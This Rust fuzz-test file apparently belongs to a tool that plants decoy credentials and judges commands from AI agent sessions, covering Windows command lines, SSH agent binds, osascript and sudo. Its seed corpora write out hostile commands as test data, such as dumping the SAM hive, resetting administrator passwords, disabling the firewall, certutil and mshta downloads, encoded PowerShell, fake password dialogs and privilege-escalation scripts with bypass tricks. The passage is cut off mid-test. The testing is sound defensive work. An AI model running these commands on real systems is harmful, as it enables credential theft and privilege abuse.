//! The canary register, root's own file that names every decoy, the code
//! identities a configuration names, and the SSH agent protocol as a
//! session's `ssh` speaks it to either proxy, fed mutated input.

#[path = "../src/cputime.rs"]
mod cputime;
#[path = "../../model/src/fuzz.rs"]
mod fuzz;

#[global_allocator]
static COUNTING: fuzz::counting::Counting = fuzz::counting::Counting;

use fuzz::Target;
use policy::canary::{self, Canary, Kind, Register, State};
use policy::{Consumer, Identity};

fn entry(id: &str, kind: Kind, path: &str, ino: u64) -> Canary {
    Canary {
        id: id.into(),
        kind,
        path: path.into(),
        dev: 16_777_232,
        ino,
        digest: (kind != Kind::Folder).then(|| "ab".repeat(32)),
        size: 100,
        mode: 0o600,
        mtime: 1_700_000_000,
        birth: Some(1_700_000_000),
        state: State::Planted,
        service: None,
        last_matched: None,
    }
}

fn registers() -> Vec<Vec<u8>> {
    let full = Register {
        on: true,
        canaries: vec![
            entry("0123456789abcdef", Kind::Aws, "/Users/e2/.aws/credentials.bak", 1),
            entry("1123456789abcdef", Kind::SshKey, "/Users/e2/.ssh/deploy_2023.bak", 2),
            entry("2123456789abcdef", Kind::Folder, "/Users/e2/.config/velmora", 3),
            entry("3123456789abcdef", Kind::Ignore, "/Users/e2/.config/velmora/.gitignore", 4),
            Canary { state: State::Removed, ..entry("5123456789abcdef", Kind::Token, "/Users/e2/.config/velmora/secrets.json", 6) },
            Canary { service: Some("stripe".into()), last_matched: Some(1_700_000_100), state: State::Pending, ..entry("6123456789abcdef", Kind::Env, "/Users/e2/.config/stripe/.env", 7) },
        ],
        known_readers: vec!["platform:com.apple.mds".into(), "team:ABCDE12345:com.example.backup".into(), format!("cdhash:{}", "0a".repeat(20))],
        ..Register::new("e2", 501, "/Users/e2")
    };
    let linux = Register { on: true, canaries: vec![entry("0123456789abcdef", Kind::Aws, "/home/e2/.aws/credentials.bak", 1)], ..Register::new("e2", 1000, "/home/e2") };
    let mut out: Vec<Vec<u8>> = [full.clone(), linux, Register::new("e2", 501, "/Users/e2")].iter().map(|r| r.render().into_bytes()).collect();
    out.push(serde_json::to_vec(&full).unwrap());
    out
}

fn lower_hex(s: &str, n: usize) -> bool {
    s.len() == n && s.bytes().all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

/// Whether `path` lies below `home` as the default APFS volume reads both,
/// which is how Guard reads every path: each component case-folded, and
/// `/System/Volumes/Data` the same place as `/`. A byte prefix is not it:
/// `/UsErs/e2/x` is inside `/Users/e2`.
fn inside(home: &str, path: &str) -> bool {
    let parts = |p: &str| {
        let mut v: Vec<String> = p.split('/').filter(|c| !c.is_empty()).map(model::name::fold).collect();
        if v.len() > 3 && v[..3] == ["system", "volumes", "data"] {
            v.drain(..3);
        }
        v
    };
    let (h, p) = (parts(home), parts(path));
    p.len() > h.len() && p[..h.len()] == h[..]
}

/// A register is taken only as Guard writes one, and reads back the same.
#[test]
fn a_register_is_taken_only_as_guard_writes_one() {
    fuzz::run(Target::new("policy-canary-register", registers()), |bytes| {
        let text = String::from_utf8_lossy(bytes);
        let Ok(r) = Register::parse(&text) else { return };
        assert!(text.len() <= canary::MAX_REGISTER);
        assert_eq!(r.version, canary::VERSION);
        assert!(!r.user.is_empty() && !r.user.contains(['/', '\0', ':']));
        assert!(r.canaries.len() <= canary::MAX_CANARIES && r.known_readers.len() <= canary::MAX_READERS);
        assert!(r.canaries.iter().filter(|c| c.service.is_some()).count() <= canary::MAX_CONTEXTUAL);
        let mut ids: Vec<&str> = r.canaries.iter().map(|c| c.id.as_str()).collect();
        ids.sort_unstable();
        ids.dedup();
        assert_eq!(ids.len(), r.canaries.len(), "an identifier given twice");
        for c in &r.canaries {
            assert!(lower_hex(&c.id, 16) && c.mode <= 0o7777, "{c:?}");
            let plain = c.path.strip_prefix('/').is_some_and(|p| p.split('/').all(|c| !c.is_empty() && c != "." && c != ".." && !c.contains('\0')));
            assert!(plain && inside(&r.home, &c.path), "{c:?} in {}", r.home);
            assert_eq!(c.digest.as_deref().is_some_and(|d| lower_hex(d, 64)), c.kind != Kind::Folder, "{c:?}");
        }
        for reader in &r.known_readers {
            assert!(Identity::parse_mac(reader).is_ok() && canary::reader_refused(reader).is_none(), "{reader:?}");
        }
        let _ = r.watched();
        let again = serde_json::to_string(&r).unwrap();
        if again.len() <= canary::MAX_REGISTER {
            assert_eq!(Register::parse(&again), Ok(r.clone()), "written again: {again}");
        }
        let rendered = r.render();
        if rendered.len() <= canary::MAX_REGISTER {
            assert_eq!(Register::parse(&rendered), Ok(r));
        }
    });
}

/// `N` bytes as hex, either case, digits alone: this test's own reading.
fn hex_bytes(s: &str, n: usize) -> Option<Vec<u8>> {
    if s.len() != 2 * n || !s.bytes().all(|b| b.is_ascii_hexdigit()) {
        return None;
    }
    Some((0..n).map(|i| u8::from_str_radix(&s[2 * i..2 * i + 2], 16).unwrap()).collect())
}

/// A code identity, a consumer and a code directory hash are taken only in
/// their forms, and a hash only as hexadecimal digits.
#[test]
fn an_identity_or_consumer_is_taken_only_in_its_forms() {
    let corpus: Vec<Vec<u8>> = [
        "platform:com.apple.mds",
        "team:ABCDE12345:com.example.backup",
        "cdhash:0123456789abcdef0123456789ABCDEF01234567",
        "ssh:platform:com.apple.ssh",
        "gh:team:VEKTX9H2N7:gh",
        "git:cdhash:0123456789abcdef0123456789abcdef01234567",
        "git:file:/usr/bin/git:sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    fuzz::run(Target::new("policy-identity", corpus).dict(&[b"+f", b"-0", b" 0"]), |bytes| {
        let spec = String::from_utf8_lossy(bytes);
        let hex = spec.split_once(':').map_or("", |(_, h)| h);
        assert_eq!(policy::parse_cdhash(&spec).map(Vec::from), hex_bytes(&spec, 20), "{spec:?}");
        if let Ok(Identity::CdHash(h)) = Identity::parse_mac(&spec) {
            assert_eq!(hex_bytes(hex, 20), Some(h.to_vec()), "{spec:?}");
        }
        if let Ok(c) = Consumer::parse(&spec) {
            let value = spec.splitn(3, ':').nth(2).unwrap_or_default();
            match c.identity {
                Identity::CdHash(h) => assert_eq!(hex_bytes(value, 20), Some(h.to_vec()), "{spec:?}"),
                Identity::File { path, sha256 } => {
                    assert!(path.starts_with('/') && !path.split('/').skip(1).any(|p| p.is_empty() || p == "." || p == ".."), "{spec:?}");
                    assert_eq!(hex_bytes(value.rsplit_once(':').unwrap().1, 32), Some(sha256.to_vec()), "{spec:?}");
                }
                Identity::Team { team, id } => assert!(team.len() == 10 && !id.is_empty(), "{spec:?}"),
                Identity::Platform(id) => assert!(!id.is_empty(), "{spec:?}"),
            }
        }
    });
}

/// A Windows command line, whatever its bytes, is read in work bounded by its
/// length, cut where no line can go on, and a line given arguments after it
/// carries all it carried.
#[test]
fn a_windows_command_line_is_read_in_bounded_work_and_carries_what_it_did() {
    use policy::win::cmdline::{Line, MAX_CHARS, NotWhole, cmd_commands, cmd_special, powershell, remote};
    let corpus: Vec<Vec<u8>> = [
        r#""C:\Program Files\x.exe" a\\"b c" d e"#,
        r#"cmd.exe /d /s /c "reg save HKLM\SAM x""#,
        r#"powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBlAFgA"#,
        r#"pwsh -i -s x -Version 7 -c:Stop-Service x"#,
        "powershell \u{2013}c Stop-Service x",
        r#"msbuild x.proj /p:A=//a/b;B=\\h\s\x /i\\?\GLOBALROOT\??\UNC\h\s"#,
        r#"mshta http://x/a.hta \\server\share\b @r.rsp"#,
        r#"a"b"" c d"#,
        "p \"\"\" \\ \\\" x\ty",
        "  p a",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let target = Target::new("win-cmdline", corpus)
        .dict(&[b"\"", b"\\", b"\\\"", b"://", b"@", b" /c ", b"-enc", b"^", b"&", b"\0", b"\\\\", b"/create", b" -i ", b"\xe2\x80\x93c ", b"/p:", b"GLOBALROOT", b"\\??\\", b"Global\\UNC\\"])
        .held(Some(fuzz::Held { per_byte: 512, base: 1 << 20 }));
    fuzz::run(target, |bytes| {
        let text = String::from_utf8_lossy(bytes);
        let line = Line::parse(&text, true);
        assert_eq!(line, Line::parse(&text, true));
        let units = text.encode_utf16().count();
        assert!(line.raw.encode_utf16().count() <= MAX_CHARS);
        assert_eq!(units > MAX_CHARS, line.not_whole == Some(NotWhole::TooLong), "cut as no line can go on");
        let chars = line.raw.chars().count();
        assert!(line.args.len() <= chars + 1 && line.shell_args.len() <= chars + 1);
        for reading in [&line.args, &line.shell_args] {
            assert!(reading.iter().map(|a| a.chars().count()).sum::<usize>() <= chars, "an argument made of more than the line");
        }
        assert_eq!(line.remote(), remote(&line.raw));
        if let Some(c) = cmd_commands(&line.raw) {
            assert!((1..=2).contains(&c.len()) && line.raw.ends_with(c[0].as_str()), "{c:?}");
        }
        let _ = (cmd_special(&line.raw), powershell(&line.args), powershell(&line.shell_args), powershell(&line.plain_args));
        assert!(line.plain_args.len() <= chars + 1, "more words than characters");
        assert_eq!(Line::parse(&text, false).not_whole, Some(NotWhole::Cut));
        // Arguments added after the line, from the same bytes.
        let at = bytes.len() / 2;
        let (base, more) = (String::from_utf8_lossy(&bytes[..at]), String::from_utf8_lossy(&bytes[at..]));
        let (a, b) = (Line::parse(&base, true), Line::parse(&format!("{base} {more}"), true));
        for t in ["/create", "-enc", "http", "\\\\", "@", "/c", "-file", "-command"] {
            assert!(!a.mentions(t) || b.mentions(t), "{t} lost: {base:?} + {more:?}");
        }
        assert!(!a.remote() || b.remote(), "{base:?} + {more:?}");
        for w in ["/create", "set", "x", "/?"] {
            assert!(!a.has_word(w) || b.has_word(w), "word {w} lost: {base:?} + {more:?}");
        }
        for allowed in [&["/enum", "/v"][..], &[][..], &["x", "/?"]] {
            assert!(!b.only_words(allowed) || a.only_words(allowed), "a word that is not allowed was lost: {base:?} + {more:?}");
        }
        assert!(!a.text_has("x") || b.text_has("x"), "{base:?} + {more:?}");
        assert!(a.not_whole.is_none() || b.not_whole.is_some(), "{base:?} + {more:?}");
        let (pa, pb) = (powershell(&a.args), powershell(&b.args));
        assert!((!pa.encoded || pb.encoded) && (!pa.command || pb.command) && (!pa.file || pb.file) && (!pa.stdin || pb.stdin), "{base:?} + {more:?}");
        if let Some(x) = cmd_commands(&a.raw) {
            let y = cmd_commands(&b.raw).unwrap_or_else(|| panic!("cmd's command lost: {base:?} + {more:?}"));
            assert!(y[0].starts_with(&x[0]), "{base:?} + {more:?}");
        }
    });
}

/// A tool judged on any line: in bounded work, the developer never, a stricter class never a
/// looser answer, and a line given words after it never looser, for every tool of the table.
#[test]
fn a_tool_is_judged_in_bounded_work_and_a_stricter_class_never_gets_less() {
    use model::{AgentKind, AgentTag, ProcessToken, Verdict};
    use policy::win::cmdline::Line;
    use policy::win::{psline, tools};
    let tag = |kind| AgentTag { kind, session: "400.1".into(), root_token: ProcessToken::for_test(400, 1), outer: None };
    let rank = |d: &policy::Decision| match d.would {
        Verdict::Allow => 0,
        Verdict::Log => 1,
        Verdict::Deny => 2,
    };
    let corpus: Vec<Vec<u8>> = [
        r"reg save \\localhost\HKLM\SAM c:\x.hiv",
        r#"net user administrator NewPass1"#,
        r#"netsh adv set allprofiles state off"#,
        r#"powershell -c "& ('Register-'+'ScheduledTask') -TaskName x""#,
        "powershell Stop-Service x; Get-Date | Set-Service y",
        "pwsh -i -e SQBlAFgA",
        r#"powershell -c "& (gcm Stop-Serv*) x; return Start-Service y""#,
        "powershell -c @'\nStop-Service x\n'@",
        r#"powershell -c "Start-Process powershell -ArgumentList '-c Stop-Service x'""#,
        r#"powershell -EncodedCommand SQBlAFgA"#,
        "schtasks /create /tn x /tr y",
        r"rundll32 \/host\share\x.dll,E",
        "wmic /node:host process call create x.exe",
        "certutil -urlcache -f http://h/a a",
        "msbuild @args.rsp",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let target = Target::new("win-tools", corpus)
        .dict(&[b"@'\n", b"$(", b"<#", b"gcm ", b"Stop-Serv*", b"\n", b"; ", b"`", b"'+'", b"\"", b"\\\\", b"-enc", b"iex ", b"/add", b"/delete", b" -c ", b"save ", b"HKLM", b"/format:", b"; ", b"| ", b"& ", b"\0", b"@"])
        .held(Some(fuzz::Held { per_byte: 512, base: 1 << 20 }));
    let names = tools::names();
    fuzz::run(target, move |bytes| {
        let text = String::from_utf8_lossy(bytes);
        let line = Line::parse(&text, true);
        let (cmds, again) = (psline::commands(&line), psline::commands(&line));
        assert_eq!(cmds, again);
        assert!(cmds.len() <= text.len() + 1 + tools::ps_all_names().len(), "more commands than words and patterns can name");
        let _ = psline::unread(&line);
        // A long line is only judged once, for the work it takes; the properties are of the short ones.
        if bytes.len() > 4096 {
            let h = bytes.iter().fold(7usize, |h, b| h.wrapping_mul(31).wrapping_add(usize::from(*b)));
            let t = tag(AgentKind::ClaudeCode);
            let _ = tools::decide_tool(names[h % names.len()], &line, Some(&policy::win::subject::Subject::of(&t)));
            return;
        }
        let at = bytes.len() / 2;
        let (base, more) = (String::from_utf8_lossy(&bytes[..at]), String::from_utf8_lossy(&bytes[at..]));
        let (a, b) = (Line::parse(&base, true), Line::parse(&format!("{base} {more}"), true));
        let cut = Line::parse(&base, false);
        // Four tools a case, by the bytes, so that every tool is met over a run and one case stays short.
        let h = bytes.iter().fold(7usize, |h, b| h.wrapping_mul(31).wrapping_add(usize::from(*b)));
        for tool in (0..4).map(|k| &names[(h + k * 17) % names.len()]) {
            assert_eq!(tools::decide_tool(tool, &line, None).would, Verdict::Allow, "{tool}: the developer is never judged");
            let ranks = [AgentKind::ClaudeCode, AgentKind::InstallScript, AgentKind::Remote].map(|k| {
                let t = tag(k);
                let t = policy::win::subject::Subject::of(&t);
                (rank(&tools::decide_tool(tool, &line, Some(&t))), rank(&tools::decide_tool(tool, &a, Some(&t))), rank(&tools::decide_tool(tool, &b, Some(&t))), rank(&tools::decide_tool(tool, &cut, Some(&t))))
            });
            assert!(ranks[0].0 <= ranks[1].0 && ranks[1].0 <= ranks[2].0, "{tool}: a stricter class got less: {text:?}");
            for (i, (_, whole, appended, cut)) in ranks.iter().enumerate() {
                // A line cut short is judged no looser than the same line whole; a word added to a line that
                // names none of what the tool reads from standard input keeps what it was.
                assert!(cut >= whole, "{tool}: class {i}: cut {base:?}");
                if !a.plain_words().is_empty() {
                    assert!(appended >= whole, "{tool}: class {i}: {base:?} + {more:?}");
                }
            }
        }
    });
}

/// An SSH string: its length in four bytes, most significant first, then
/// its bytes.
fn s(b: &[u8]) -> Vec<u8> {
    [&(b.len() as u32).to_be_bytes()[..], b].concat()
}

/// The SSH string at the front of `b` and what follows it, by this test's
/// own reading.
fn take(b: &[u8]) -> Option<(&[u8], &[u8])> {
    let (len, rest) = b.split_first_chunk::<4>()?;
    let n = usize::try_from(u32::from_be_bytes(*len)).ok()?;
    (rest.len() >= n).then(|| rest.split_at(n))
}

fn host_key(n: u8) -> Vec<u8> {
    [s(b"ssh-ed25519"), s(&[n; 32])].concat()
}

const HOSTBOUND: &[u8] = b"publickey-hostbound-v00@openssh.com";

fn bind_message(host: &[u8], sid: &[u8], flag: u8) -> Vec<u8> {
    [vec![policy::agent::EXTENSION], s(policy::agent::SESSION_BIND), s(host), s(sid), s(b"signature"), vec![flag]].concat()
}

fn sign_message(sid: &[u8], method: &[u8], host: Option<&[u8]>) -> Vec<u8> {
    let key = host_key(0x55);
    let mut data = [s(sid), vec![policy::agent::USERAUTH_REQUEST], s(b"dev"), s(b"ssh-connection"), s(method), vec![1], s(b"ssh-ed25519"), s(&key)].concat();
    if let Some(h) = host {
        data.extend(s(h));
    }
    [vec![policy::agent::SIGN_REQUEST], s(&key), s(&data), vec![0; 4]].concat()
}

/// A session bind's host key, session and flag, when the bytes after its
/// number are exactly one, by this test's own reading of `PROTOCOL.agent`.
fn whole_bind(after: &[u8]) -> Option<(&[u8], &[u8], u8)> {
    let (_, rest) = take(after)?;
    let (host, rest) = take(rest)?;
    let (sid, rest) = take(rest)?;
    let (_signature, rest) = take(rest)?;
    match rest {
        [flag @ (0 | 1)] if !host.is_empty() && !sid.is_empty() => Some((host, sid, *flag)),
        _ => None,
    }
}

/// Whether a sign request's bytes after its number ask a signature of a
/// sign-in to session `sid`, on `host` where the method names one, by the
/// key asked to sign: RFC 4252's request, as OpenSSH's agent reads it.
fn signs_in(after: &[u8], sid: &[u8], host: &[u8]) -> bool {
    let read = || -> Option<bool> {
        let (key, rest) = take(after)?;
        let (data, flags) = take(rest)?;
        let (session, rest) = take(data)?;
        let (&kind, rest) = rest.split_first()?;
        let (_user, rest) = take(rest)?;
        let (service, rest) = take(rest)?;
        let (method, rest) = take(rest)?;
        let (&follows, rest) = rest.split_first()?;
        let (_algorithm, rest) = take(rest)?;
        let (blob, rest) = take(rest)?;
        let on_host = match method {
            b"publickey" => rest.is_empty(),
            HOSTBOUND => take(rest) == Some((host, &[][..])),
            _ => false,
        };
        Some(flags.len() == 4 && session == sid && kind == policy::agent::USERAUTH_REQUEST && service == b"ssh-connection" && follows == 1 && blob == key && on_host)
    };
    read() == Some(true)
}

/// A stream of agent messages from a session's `ssh`: each message read
/// exactly as its length says, or refused, and each judged as the rules
/// say, by this test's own reading of each: the list of keys passed; one
/// whole bind for signing in to another host passed, once; a signature only
/// of a sign-in to the very session and host the agent accepted a bind for;
/// a bind for forwarding, for this machine, or not whole, the end; anything
/// else refused.
#[test]
fn an_agent_message_is_read_whole_and_judged_only_as_the_rules_allow() {
    use policy::agent::{Binding, EXTENSION, Ended, MAX_MESSAGE, REQUEST_IDENTITIES, SESSION_BIND, SIGN_REQUEST, Step, read_message, write_message};
    let frame = |bodies: &[Vec<u8>]| -> Vec<u8> { bodies.iter().flat_map(|b| s(b)).collect() };
    let sid = [7u8; 32];
    let corpus = vec![
        frame(&[vec![REQUEST_IDENTITIES], bind_message(&host_key(1), &sid, 0), sign_message(&sid, HOSTBOUND, Some(&host_key(1))), sign_message(&sid, b"publickey", None)]),
        frame(&[bind_message(&host_key(9), &sid, 0), vec![REQUEST_IDENTITIES]]),
        frame(&[bind_message(&host_key(1), &sid, 1)]),
        frame(&[sign_message(&sid, b"publickey", None), vec![17, 0, 0, 0, 1, b'k'], vec![19], vec![22, 0, 0, 0, 0], [vec![EXTENSION], s(b"other@example.com")].concat()]),
    ];
    fuzz::run(Target::new("policy-agent", corpus).dict(&[SESSION_BIND, HOSTBOUND, b"publickey", b"ssh-connection", &[0, 0, 0, 0x20]]), |bytes| {
        let own = vec![host_key(9)];
        let mut binding = Binding::default();
        let mut bound: Option<(Vec<u8>, Vec<u8>)> = None;
        let mut tried = false;
        let mut rest = bytes;
        loop {
            let mut cursor = std::io::Cursor::new(rest);
            let got = read_message(&mut cursor);
            let len = rest.first_chunk::<4>().map(|l| u32::from_be_bytes(*l) as usize);
            let body = match (rest.len(), len) {
                (0, _) => {
                    assert!(matches!(got, Ok(None)), "{got:?}");
                    return;
                }
                (_, Some(n)) if (1..=MAX_MESSAGE).contains(&n) && rest.len() >= 4 + n => {
                    let body = got.expect("a whole message").expect("a message");
                    assert_eq!((body.as_slice(), cursor.position()), (&rest[4..4 + n], 4 + n as u64));
                    let mut again = Vec::new();
                    write_message(&mut again, &body).unwrap();
                    assert_eq!(again, rest[..4 + n]);
                    body
                }
                (_, n) => {
                    assert!(got.is_err(), "{got:?}");
                    if n.is_some_and(|n| n == 0 || n > MAX_MESSAGE) {
                        assert_eq!(cursor.position(), 4, "nothing past a length out of bounds is read");
                    }
                    return;
                }
            };
            rest = &rest[4 + body.len()..];
            let after = &body[1..];
            let expected = match body[0] {
                REQUEST_IDENTITIES if after.is_empty() => Step::Pass,
                SIGN_REQUEST if bound.as_ref().is_some_and(|(h, sid)| signs_in(after, sid, h)) => Step::Pass,
                EXTENSION if take(after).is_some_and(|(name, _)| name == SESSION_BIND) => match whole_bind(after) {
                    Some((_, _, 1)) => Step::End(Ended::Forwarding),
                    Some((h, _, _)) if own.iter().any(|o| o == h) => Step::End(Ended::ThisMachine),
                    Some(_) if tried || bound.is_some() => Step::End(Ended::BadBind),
                    Some((h, sid, _)) => Step::Bind { hostkey: h.to_vec(), session_id: sid.to_vec() },
                    None => Step::End(Ended::BadBind),
                },
                _ => Step::Refuse(""),
            };
            match (binding.judge(&body, &own), expected) {
                (Step::Refuse(why), Step::Refuse(_)) => assert!(!why.is_empty()),
                (Step::Bind { hostkey, session_id }, expected) => {
                    assert_eq!(Step::Bind { hostkey: hostkey.clone(), session_id: session_id.clone() }, expected, "{}", fuzz::show(&body, 256));
                    tried = true;
                    // The agent's answer, either way, as the case has it.
                    let answer = [if body.len() % 2 == 0 { policy::agent::SUCCESS } else { policy::agent::FAILURE }];
                    if answer == [policy::agent::SUCCESS] {
                        bound = Some((hostkey.clone(), session_id.clone()));
                    }
                    binding.answered(hostkey, session_id, &answer);
                }
                (Step::End(e), expected) => {
                    assert_eq!(Step::End(e), expected, "{}", fuzz::show(&body, 256));
                    return;
                }
                (got, expected) => assert_eq!(got, expected, "{}", fuzz::show(&body, 256)),
            }
        }
    });
}

/// An agent's osascript script text is judged without a panic, and a text
/// refused stays refused when anything is put after it, on a line of its own
/// in the same argument or in more, except where what results is wholly a
/// notification, which is exempt: an unfinished notification that holds the
/// words, finished by what is put after it, is one. Put straight after,
/// letters make its last word another word, which is the rule's own meaning
/// of a whole word.
#[test]
fn an_osascript_text_is_judged_and_a_refusal_stands_when_more_is_added() {
    let tag = model::AgentTag {
        kind: model::AgentKind::ClaudeCode,
        session: "800.2".into(),
        root_token: model::ProcessToken::for_test(800, 2),
        outer: None,
    };
    let corpus: Vec<Vec<u8>> = [
        "display dialog \"Password:\" default answer \"\" with hidden answer",
        "do shell script \"id\" with administrator privileges",
        "Application.currentApplication().displayDialog('x', {defaultAnswer: '', hiddenAnswer: true})",
        "display dialog \"x\" default answer \"\" with ¬\nhidden answer",
        "display dialog \"x\" given «property htxt»:true",
        "display dialog \"x\" with hidden (* c *) answer",
        "a.displayDialog('x', {h\\u0069ddenAnswer: true})",
        "display notification \"hidden answer\" with title \"built\"",
        "display notification \"built\" with title \"Guard\"",
        "tell application \"Terminal\" to do script \"x\"",
        "display dialog \"x\"",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    fuzz::run(Target::new("policy-osascript-text", corpus).dict(&[b"hidden", b"answer", b"administrator", b"privileges", b"\xc2\xac", b"-e", b"\n"]), move |bytes| {
        let (a, b) = bytes.split_at(bytes.len() / 2);
        let (a, b) = (String::from_utf8_lossy(a).into_owned(), String::from_utf8_lossy(b).into_owned());
        let one = |text: &str| vec!["osascript".to_owned(), "-e".to_owned(), text.to_owned()];
        let d = policy::prompt::decide_osascript(&one(&a), Some(&tag));
        let judged = (d.would, d.rule);
        assert!(judged == (model::Verdict::Allow, None) || judged == (model::Verdict::Deny, Some(policy::prompt::RULE)), "{a:?}");
        assert_eq!(policy::prompt::decide_osascript(&one(&a), None).would, model::Verdict::Allow, "the developer's own");
        if d.would == model::Verdict::Deny {
            for joined in [format!("{a}\n{b}"), format!("{a} {b}"), format!("{a}.{b}")] {
                if policy::script::notification_only(&[&joined]) {
                    continue;
                }
                assert_eq!(policy::prompt::decide_osascript(&one(&joined), Some(&tag)).would, model::Verdict::Deny, "{a:?} then {b:?}");
            }
            let mut more = one(&a);
            more.extend(["-e".to_owned(), b.clone()]);
            assert_eq!(policy::prompt::decide_osascript(&more, Some(&tag)).would, model::Verdict::Deny, "{a:?} then another -e {b:?}");
            more.push(b);
            assert_eq!(policy::prompt::decide_osascript(&more, Some(&tag)).would, model::Verdict::Deny);
        }
    });
}

/// sudo's arguments, split at each zero byte, as a session's run gives them:
/// at most a few thousand, each however long the bytes make it.
fn sudo_args(bytes: &[u8]) -> Vec<String> {
    bytes.split(|b| *b == 0).take(4096).map(|a| String::from_utf8_lossy(a).into_owned()).collect()
}

/// A run of sudo as a session gives it, however mutated: never judged
/// outside a session, refused whenever it was not read whole, let through
/// only as the rule says (a reading option, no command but after `-l`), and
/// a refusal stays one when an operand follows. What is let through still
/// asks for a command to be refused once two operands follow, and the record
/// of any run is the same three fixed words and never longer than they are.
#[test]
fn a_run_of_sudo_is_judged_only_as_the_rule_says() {
    use model::{AgentKind, AgentTag, ProcessToken};
    use policy::elevate::{self, Tool};
    let session = AgentTag { kind: AgentKind::ClaudeCode, session: "800.2".into(), root_token: ProcessToken::for_test(800, 2), outer: None };
    let corpus: Vec<Vec<u8>> = [
        &b"sudo\0-k"[..],
        b"sudo\0-l\0ls",
        b"sudo\0-u\0root\0id",
        b"sudo\0-nv",
        b"sudo\0--list",
        b"sudo\0--reset-timestamp",
        b"sudo\0-S\0-v",
        b"sudo\0--\0-l",
        b"sudo\0FOO=bar\0-k",
        b"sudo\0-p\0prompt\0-K",
        b"sudo\0-hhost\0-l",
        b"su\0-l\0root",
    ]
    .iter()
    .map(|c| c.to_vec())
    .chain([[&b"sudo\0-"[..], &[b'k'; 300]].concat()])
    .collect();
    fuzz::run(Target::new("policy-sudo-args", corpus).dict(&[b"\0-k\0", b"\0-l\0", b"\0--\0", b"\0-", b"\0--list\0", b"\0--reset-timestamp\0", b"=", b"\0"]), move |bytes| {
        let a = sudo_args(bytes);
        let shown = || fuzz::show(bytes, 200);
        for whole in [true, false] {
            for tool in [Tool::Sudo, Tool::Su, Tool::Login, Tool::AuthTrampoline, Tool::Authopen] {
                assert_eq!(elevate::decide_exec(tool, &a, whole, None), policy::Decision::ALLOW, "outside a session: {}", shown());
            }
        }
        let judged = |a: &[String]| elevate::decide_exec(Tool::Sudo, a, true, Some(&session));
        assert_ne!(elevate::decide_exec(Tool::Sudo, &a, false, Some(&session)), policy::Decision::ALLOW, "not read whole: {}", shown());
        let kept = elevate::record_args(Tool::Sudo, &a, true);
        assert!(kept.iter().map(String::len).sum::<usize>() < 120, "{kept:?}");
        assert!(elevate::detail_of(&kept).is_some(), "{kept:?}");
        let reads = judged(&a) == policy::Decision::ALLOW;
        let mut one = a.clone();
        one.push("x".into());
        let mut two = one.clone();
        two.push("x".into());
        if !reads {
            assert_ne!(judged(&one), policy::Decision::ALLOW, "an operand after a refusal: {}", shown());
        }
        let lists = kept[1].contains('l');
        match (reads, lists) {
            (true, false) => assert_ne!(judged(&two), policy::Decision::ALLOW, "a command after a reading run: {}", shown()),
            (true, true) => assert_eq!(judged(&two), policy::Decision::ALLOW, "a command to ask about: {}", shown()),
            _ => {}
        }
        if reads {
            assert!(elevate::sudo_reads_only(&a, true) && !elevate::sudo_reads_only(&a, false), "{}", shown());
        }
    });
}

/// Script text is judged and put in the form a record keeps without a panic,
/// in one pass, a text refused stays refused under any prefix and any wrapper
/// (every bypass found of the earlier readings was a comment or a literal
/// opened before the words, or a quote or a comment closed after them), and
/// the form never holds a word that is not one of the list: it is `_`, a word
/// of the list, a space or a mark, never more than a few marks together, holds
/// no digit, is no longer than the text,
/// and is its own form. Letters put straight against a word make it another
/// word, which is the rule's own meaning of a whole word, so the prefix and the
/// suffix are set apart by a line break, a space or a mark.
#[test]
fn script_text_is_judged_and_put_in_the_form_and_a_refusal_stands_under_any_wrapper() {
    use policy::script::{asks, vocabulary_form, MOST_MARKS, VOCABULARY};
    let corpus: Vec<Vec<u8>> = [
        "display dialog \"Password:\" default answer \"\" with hidden answer",
        "do shell script \"id\" password \"hunter2\" with administrator privileges",
        "set a to \"(*\"\ndisplay dialog \"x\" default answer \"\" with hidden answer\n-- *)",
        "(* \"*)\" *)\ndisplay dialog \"x\" with hidden answer",
        "var a = '/*'; app.doShellScript('id', {administratorPrivileges: true}) // */",
        "var r = /\"/; app.doShellScript('id', {administratorPrivileges: true})",
        "`${app.doShellScript('id', {administratorPrivileges: true})}`",
        "set |a\\|b| to (display dialog \"x\" with hidden answer)",
        "a.doShellScript('id', {'\\141dministratorPrivileges': true})",
        "given «class htxt»:true",
        "<!--\napp.doShellScript('id', {administratorPrivileges: true})\n-->",
        "-- don't prompt twice\ndo shell script \"make\" password \"hunter2\" with administrator privileges",
        "run script \"run script \\\"with hidden answer\\\"\"",
        "set p to 4815162342\ndo shell script \"id\" password p",
        "set p to \"-+=-|:;;;;;;;;;;;\"\ndo shell script \"id\" password p with administrator privileges",
        "display notification \"the hidden answer\" with title \"t\"",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    fuzz::run(
        Target::new("policy-script-text", corpus).dict(&[b"hidden", b"answer", b"administrator", b"privileges", b"run script", b"password", b"(*", b"*)", b"/*", b"*/", b"--", b"//", b"\\u", b"\\x", b"\\1", b"\"", b"'", b"`", b"${", b"|", b"\xc2\xab", b"\xc2\xac", b"\n"]),
        |bytes| {
            let text = String::from_utf8_lossy(bytes).into_owned();
            let asked = asks(&[&text]);
            let form = vocabulary_form(&text);
            assert!(form.len() <= text.len(), "{text:?}");
            assert!(!form.bytes().any(|c| c.is_ascii_digit()), "{text:?} gave {form:?}");
            let mut run = 0;
            for c in form.chars() {
                match c {
                    c if c.is_ascii_alphanumeric() || c == '_' || c == '$' => run = 0,
                    ' ' => {}
                    _ => run += 1,
                }
                assert!(run <= MOST_MARKS, "{text:?} gave {form:?}");
            }
            for word in form.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '$')) {
                assert!(word.is_empty() || word == "_" || VOCABULARY.binary_search(&word.to_ascii_lowercase().as_str()).is_ok(), "{word:?} in {form:?} from {text:?}");
            }
            assert_eq!(vocabulary_form(&form), form, "a form is its own form: {text:?}");
            if asked && text.len() <= 2048 {
